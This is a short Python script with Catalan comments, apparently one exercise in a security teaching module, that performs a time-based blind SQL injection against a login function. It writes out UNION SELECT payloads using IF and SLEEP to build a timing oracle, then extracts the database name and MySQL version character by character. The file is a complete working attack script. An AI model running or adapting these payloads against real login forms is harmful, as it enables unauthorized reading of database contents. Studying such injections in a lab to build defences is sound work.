# m3 · atac 3: sqli cega basada en temps a "iniciar sessio"
# l'app sempre respon el mateix ("usuari o contrasenya incorrectes"), aixi que la pista es el temps:
# si la condicio es certa MySQL fa SLEEP(1) i la resposta triga un segon mes

from comu import cronometrar, extreure, operacions, titol

ESPERA = 1.0


def oracle(condicio):
    # UNION amb una sola fila, perque el SLEEP s'executi un cop i no un per cada usuari
    payload = f"zz' UNION SELECT IF(({condicio}), SLEEP({ESPERA}), 0), 'a', 'b', 'c', 'd' -- "
    return cronometrar(operacions.iniciar_sessio, payload, "qualsevol") > ESPERA * 0.8


titol("Comprovació: la condició certa triga més que la falsa?")
t_certa = cronometrar(operacions.iniciar_sessio, "zz' UNION SELECT IF(1=1, SLEEP(1), 0), 'a', 'b', 'c', 'd' -- ", "x")
t_falsa = cronometrar(operacions.iniciar_sessio, "zz' UNION SELECT IF(1=2, SLEEP(1), 0), 'a', 'b', 'c', 'd' -- ", "x")
print(f"  1=1 -> {t_certa:.2f} s   ·   1=2 -> {t_falsa:.2f} s")
if t_certa < ESPERA * 0.8:
    print("  No hi ha diferència de temps. L'atac no ha funcionat.")
    raise SystemExit

titol("Nom de la base de dades (lletra a lletra, mirant el rellotge)")
extreure(oracle, "SELECT DATABASE()", maxim=20)

titol("Versió de MySQL")
extreure(oracle, "SELECT VERSION()", maxim=10)
